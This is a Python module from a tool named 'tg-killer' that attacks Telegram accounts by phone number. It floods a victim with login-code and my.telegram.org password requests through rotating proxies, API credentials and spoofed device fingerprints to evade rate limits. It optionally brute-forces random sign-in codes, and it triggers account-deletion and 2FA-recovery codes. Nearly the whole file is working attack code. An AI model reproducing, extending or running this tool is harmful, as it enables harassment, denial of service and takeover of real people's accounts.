# -*- coding: utf-8 -*-
"""mt.py — MTProto-снайпер и режимы авторизации tg-killer."""
import asyncio
import os
import random
import re
from collections import Counter

import web

try:
    from telethon import TelegramClient, functions, types
    from telethon.errors import (
        ApiIdInvalidError, AuthKeyUnregisteredError, BadRequestError,
        CodeHashInvalidError, FloodError, FloodWaitError, ForbiddenError,
        PhoneCodeExpiredError, PhoneCodeInvalidError, PhoneNumberBannedError,
        PhoneNumberFloodError, PhoneNumberInvalidError, RPCError,
        SendCodeUnavailableError, SessionPasswordNeededError,
    )
    from telethon.network.connection import ConnectionTcpFull
    from telethon.network.connection.tcpmtproxy import ConnectionTcpMTProxyRandomizedIntermediate
    from telethon.sessions import StringSession
    HAS_TELETHON = True
except ImportError:
    HAS_TELETHON = False

HERE = os.path.dirname(os.path.abspath(__file__))


def _proxy_tuple(p):
    proto = str(p[0]).lower()
    if proto not in ("socks5", "socks5h", "socks4", "socks4a", "http", "https"):
        return None
    return (proto, p[1], int(p[2]), True,
            p[3] if len(p) > 3 else None, p[4] if len(p) > 4 else None)


class SessionSniper:
    """Свежая сессия, api-пара, DC и транспорт на каждый auth.sendCode."""

    def __init__(self, phone, pairs=None, pool=None, code_phase=False,
                 codes_per_hit=10, timeout=20, verified_share=0.75):
        self.phone = phone
        self.pairs = pairs or web.load_pairs()
        self.pool = pool or web.ProxyPool()
        self.verified = set(web.VERIFIED_PAIRS)
        self.verified_pairs = [p for p in self.pairs if p in self.verified]
        self.verified_share = verified_share
        self.code_phase = code_phase
        self.codes_per_hit = codes_per_hit
        self.timeout = timeout
        self.flood_max = 0
        self.stats = Counter()

    def _pick_pair(self):
        if self.verified_pairs and random.random() < self.verified_share:
            return random.choice(self.verified_pairs)
        return random.choice(self.pairs)

    def _pick_transport(self):
        r = random.random()
        mt = self.pool.pick_mt()
        if mt and r < 0.45:
            return {"conn": ConnectionTcpMTProxyRandomizedIntermediate,
                    "proxy": (mt[0], int(mt[1]), mt[2]),
                    "via": f"mtproxy:{mt[0]}", "item": mt,
                    "dc": random.choice(list(web.DCS))}
        p = self.pool.pick_any()
        if p and r < 0.88:
            pr = _proxy_tuple(p)
            if pr:
                return {"conn": ConnectionTcpFull, "proxy": pr,
                        "via": f"{p[0]}:{p[1]}", "item": p,
                        "dc": random.choice(list(web.DCS))}
        return {"conn": ConnectionTcpFull, "proxy": None, "via": "direct",
                "item": None, "dc": random.choice(list(web.DCS))}

    def _client(self, tr, pair, fp):
        ip, port = web.DCS[tr["dc"]]
        sess = StringSession()
        sess.set_dc(tr["dc"], ip, port)
        return TelegramClient(
            sess, pair[0], pair[1], connection=tr["conn"], proxy=tr["proxy"],
            device_model=fp["device_model"], system_version=fp["system_version"],
            app_version=fp["app_version"], lang_code=fp["lang_code"],
            system_lang_code=fp["system_lang_code"],
            request_retries=1, connection_retries=1, auto_reconnect=False,
            timeout=self.timeout,
        )

    async def _attempt(self, tr, pair, fp):
        client = self._client(tr, pair, fp)
        via = tr["via"]
        try:
            await asyncio.wait_for(client.connect(), timeout=self.timeout)
            settings = types.CodeSettings(
                allow_flashcall=random.choice([True, False]),
                current_number=True,
                allow_app_hash=random.choice([True, False]),
                allow_missed_call=True,
                allow_firebase=random.choice([True, False]),
            )
            r = await asyncio.wait_for(client(functions.auth.SendCodeRequest(
                phone_number=self.phone, api_id=pair[0], api_hash=pair[1],
                settings=settings)), timeout=self.timeout)
            detail = f"SentCode via {via} api={pair[0]} dc{tr['dc']}"
            if self.code_phase and getattr(r, "phone_code_hash", None):
                for _ in range(self.codes_per_hit):
                    code = "".join(random.choices("0123456789", k=5))
                    try:
                        await asyncio.wait_for(client(functions.auth.SignInRequest(
                            phone_number=self.phone, phone_code=code,
                            phone_code_hash=r.phone_code_hash)), timeout=self.timeout)
                        detail += " signin=OK"
                        break
                    except (PhoneCodeInvalidError, PhoneCodeExpiredError,
                            CodeHashInvalidError):
                        detail += " code=invalid"
                    except SessionPasswordNeededError:
                        detail += " 2fa=on"
                        break
                    except FloodWaitError as e:
                        self.flood_max = max(self.flood_max, e.seconds)
                        return {"status": "flood", "detail": f"{detail} FLOOD_WAIT {e.seconds}", "flood_wait": e.seconds}
            if tr["item"] is not None:
                self.pool.report(tr["item"], True)
            return {"status": "sent", "detail": detail, "flood_wait": 0,
                    "api_id": pair[0], "hash": getattr(r, "phone_code_hash", "")}
        except (PhoneNumberFloodError, PhoneNumberBannedError) as e:
            if tr["item"] is not None:
                self.pool.report(tr["item"], True)
            return {"status": "banned", "detail": f"{type(e).__name__} via {via}", "flood_wait": 0}
        except FloodWaitError as e:
            self.flood_max = max(self.flood_max, e.seconds)
            if tr["item"] is not None:
                self.pool.report(tr["item"], True)
            return {"status": "flood", "detail": f"FLOOD_WAIT {e.seconds} via {via}", "flood_wait": e.seconds}
        except (SendCodeUnavailableError, PhoneNumberInvalidError,
                ApiIdInvalidError, AuthKeyUnregisteredError, BadRequestError,
                ForbiddenError) as e:
            if tr["item"] is not None:
                self.pool.report(tr["item"], True)
            st = "captcha" if isinstance(e, ForbiddenError) else "invalid"
            return {"status": st, "detail": f"{type(e).__name__}: {str(e)[:90]} via {via}", "flood_wait": 0}
        except (ConnectionError, OSError, asyncio.TimeoutError) as e:
            if tr["item"] is not None:
                self.pool.report(tr["item"], False)
            return {"status": "net", "detail": f"{type(e).__name__} via {via}", "flood_wait": 0}
        except (FloodError, RPCError, Exception) as e:
            if tr["item"] is not None:
                self.pool.report(tr["item"], True)
            return {"status": "err", "detail": f"{type(e).__name__}: {str(e)[:90]} via {via}", "flood_wait": 0}
        finally:
            try:
                await client.disconnect()
            except Exception:
                pass

    async def one_hit(self):
        tr = self._pick_transport()
        pair = self._pick_pair()
        fp = web.new_fingerprint(pair[0])
        res = await self._attempt(tr, pair, fp)
        if res["status"] == "net" and tr["proxy"] is not None:
            direct = {"conn": ConnectionTcpFull, "proxy": None, "via": "direct",
                      "item": None, "dc": tr["dc"]}
            fb = await self._attempt(direct, pair, fp)
            fb["detail"] += f" (direct fallback after {tr['via']})"
            fb["fallback"] = fb["status"] != "net"
            return fb
        return res

    async def run(self, hits=10, workers=4, on_event=None, limiter=None):
        sem = asyncio.Semaphore(max(1, workers))
        stop = asyncio.Event()

        async def wrap():
            if limiter is not None:
                await limiter.acquire()
            else:
                await sem.acquire()
                if stop.is_set():
                    sem.release()
                    return
            try:
                res = await self.one_hit()
            finally:
                if limiter is not None:
                    limiter.release(res["status"] in ("sent", "ok"), res.get("flood_wait", 0) > 0)
                else:
                    sem.release()
            self.stats[res["status"]] += 1
            if res["status"] == "banned":
                stop.set()
            if on_event:
                on_event(res)
            return res

        return await asyncio.gather(*(wrap() for _ in range(max(1, hits))), return_exceptions=True)

    def dry_run(self, hits=5):
        out = []
        for _ in range(max(1, hits)):
            tr = self._pick_transport()
            pair = self._pick_pair()
            fp = web.new_fingerprint(pair[0])
            out.append({"via": tr["via"], "dc": tr["dc"], "api_id": pair[0],
                        "device": fp["device_model"], "phone": self.phone})
        return out


def live_session(path=None):
    """Открывает account.session для режимов delete / 2fa / recover."""
    if not HAS_TELETHON:
        raise RuntimeError("telethon is required")
    p = path or os.path.join(HERE, "account.session")
    if not os.path.exists(p):
        return None
    return TelegramClient(p, 2040, "b18441a1ff607e10a989891a5462e627")


async def site_hit(phone, pool=None, timeout=12):
    """POST my.telegram.org/auth/send_password -> код подтверждения в 777000."""
    import aiohttp
    pack = web.phone_pack(phone)
    entry = web.ua_entry()
    h = web.headers_for(entry, "my.telegram.org", "POST")
    proxy = (pool or web.ProxyPool()).http_url()
    try:
        async with aiohttp.ClientSession(proxy=proxy) as s:
            async with s.post("https://my.telegram.org/auth/send_password",
                              data={"phone": "+" + pack["ph"]}, headers=h,
                              timeout=timeout, ssl=False) as r:
                txt = await r.text(errors="ignore")
                return {"status": "site" if r.status == 200 else "http",
                        "detail": f"send_password -> {r.status} {txt[:80]}"}
    except Exception as e:
        return {"status": "net", "detail": f"send_password -> {type(e).__name__}: {e}"}


async def session_modes(mode, hits, pause=2.0, phone=None, code=None, path=None):
    """Режимы, требующие живую сессию: delete, 2fa, auth, recover."""
    import aiohttp
    client = live_session(path)
    if client is None and (mode != "recover" or not (phone and code)):
        return [{"status": "no_session",
                 "detail": "account.session not found (not included in public build)"}]
    out = []
    try:
        if client is not None:
            await client.connect()
            if not await client.is_user_authorized():
                return [{"status": "no_session", "detail": "account.session is not authorized"}]
            me = await client.get_me()
            phone = phone or me.phone
        for i in range(max(1, hits)):
            try:
                if mode == "2fa":
                    await client(functions.auth.RequestPasswordRecoveryRequest())
                    out.append({"status": "2fa", "detail": "password recovery code requested"})
                elif mode == "delete":
                    msgs = await client.get_messages(777000, limit=30)
                    found = None
                    for m in msgs:
                        mm = re.search(r"tg://confirmphone\?authorization=([a-zA-Z0-9_-]+)", m.message or "")
                        if mm:
                            found = mm.group(1)
                            break
                    if not found:
                        out.append({"status": "no_hash", "detail": "no confirmphone hash in 777000"})
                    else:
                        await client(functions.account.SendConfirmPhoneCodeRequest(
                            hash=found, settings=types.CodeSettings()))
                        out.append({"status": "delete", "detail": "confirmphone code requested"})
                elif mode == "recover" and code:
                    pair = random.choice(web.VERIFIED_PAIRS)
                    sess = StringSession()
                    ip, port = web.DCS[2]
                    sess.set_dc(2, ip, port)
                    fp = web.new_fingerprint(pair[0])
                    tmp = TelegramClient(sess, pair[0], pair[1],
                                         device_model=fp["device_model"],
                                         system_version=fp["system_version"],
                                         app_version=fp["app_version"],
                                         lang_code=fp["lang_code"],
                                         system_lang_code=fp["system_lang_code"])
                    try:
                        await tmp.connect()
                        sent = await tmp(functions.auth.SendCodeRequest(
                            phone_number=phone, api_id=pair[0], api_hash=pair[1],
                            settings=types.CodeSettings()))
                        await tmp(functions.auth.SignInRequest(
                            phone_number=phone, phone_code=code,
                            phone_code_hash=sent.phone_code_hash))
                        backup = (path or os.path.join(HERE, "account.session")) + ".bak"
                        if os.path.exists(path or os.path.join(HERE, "account.session")):
                            os.replace(path or os.path.join(HERE, "account.session"), backup)
                        tmp.session.save()
                        out.append({"status": "recovered", "detail": "signed in and saved account.session"})
                    except SessionPasswordNeededError:
                        out.append({"status": "2fa_required",
                                    "detail": "cloud password required; not bruteforced"})
                    except Exception as e:
                        out.append({"status": "err", "detail": f"{type(e).__name__}: {str(e)[:100]}"})
                    finally:
                        await tmp.disconnect()
                else:
                    out.append({"status": "err", "detail": f"unsupported session mode {mode}"})
            except Exception as e:
                out.append({"status": "err", "detail": f"{type(e).__name__}: {str(e)[:100]}"})
            if i + 1 < hits:
                await asyncio.sleep(pause)
    finally:
        if client is not None:
            await client.disconnect()
    return out


async def auth_flood(mode, phone, hits=10, workers=4, pause=1.0, pool=None, code=None, on_event=None):
    """Единая точка входа для режимов auth_flood: site / login / mix / session."""
    pool = pool or web.ProxyPool()
    results = []
    if mode in ("login", "mix"):
        sniper = SessionSniper(phone, pool=pool)
        n = hits if mode == "login" else max(1, hits // 2)
        for r in await sniper.run(n, workers, on_event):
            if isinstance(r, dict):
                results.append(r)
    if mode in ("site", "mix"):
        n = hits if mode == "site" else hits - len(results)
        for _ in range(max(0, n)):
            r = await site_hit(phone, pool)
            results.append(r)
            if on_event:
                on_event(r)
    if mode in ("delete", "2fa", "auth", "recover"):
        results.extend(await session_modes(mode, hits, pause, phone, code))
        if on_event:
            for r in results:
                on_event(r)
    return results
